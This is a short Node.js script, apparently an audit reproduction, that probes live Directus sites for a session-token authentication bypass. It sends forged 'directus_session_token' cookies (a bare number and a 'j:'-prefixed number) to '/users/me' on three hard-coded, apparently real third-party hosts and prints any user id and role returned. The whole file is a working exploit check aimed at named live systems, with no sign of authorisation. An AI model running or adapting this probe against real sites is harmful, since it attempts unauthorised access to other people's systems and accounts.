// Read-only probe of live Directus MySQL/MariaDB sites.
//
//   node audit/repro/directus-live-probe.mjs [host:prefix ...]
const targets = process.argv.slice(2).length
  ? process.argv.slice(2).map((arg) => {
      const split = arg.lastIndexOf(":");
      return { host: arg.slice(0, split), prefix: arg.slice(split + 1) };
    })
  : [
      { host: "https://cms-staging.serviceevisa.com", prefix: "7" },
      { host: "https://hudsci.trackvision.ai", prefix: "4" },
      { host: "https://studio.contactphoto.com", prefix: "1" },
    ];

const ask = async (host, prefix, kind) => {
  const path = "/users/me?fields=id,status,role";
  const cookie =
    kind === "none"
      ? undefined
      : kind === "literal"
        ? `directus_session_token=${prefix}`
        : `directus_session_token=j:${prefix}`;
  try {
    const response = await fetch(`${host}${path}`, {
      headers: { accept: "application/json", ...(cookie ? { cookie } : {}) },
      signal: AbortSignal.timeout(15000),
    });
    const text = await response.text();
    return { status: response.status, text: text.replace(/\s+/g, " ") };
  } catch (error) {
    return { status: "ERR", text: error.name };
  }
};

for (const target of targets) {
  const none = await ask(target.host, target.prefix, "none");
  const literal = await ask(target.host, target.prefix, "literal");
  const numeric = await ask(target.host, target.prefix, "numeric");
  console.log(`${target.host}  prefix=${target.prefix}`);
  console.log(`  no cookie        ${none.status} ${none.text}`);
  console.log(`  cookie token=${target.prefix}  ${literal.status} ${literal.text}`);
  console.log(`  cookie j:${target.prefix}     ${numeric.status} ${numeric.text}`);
}
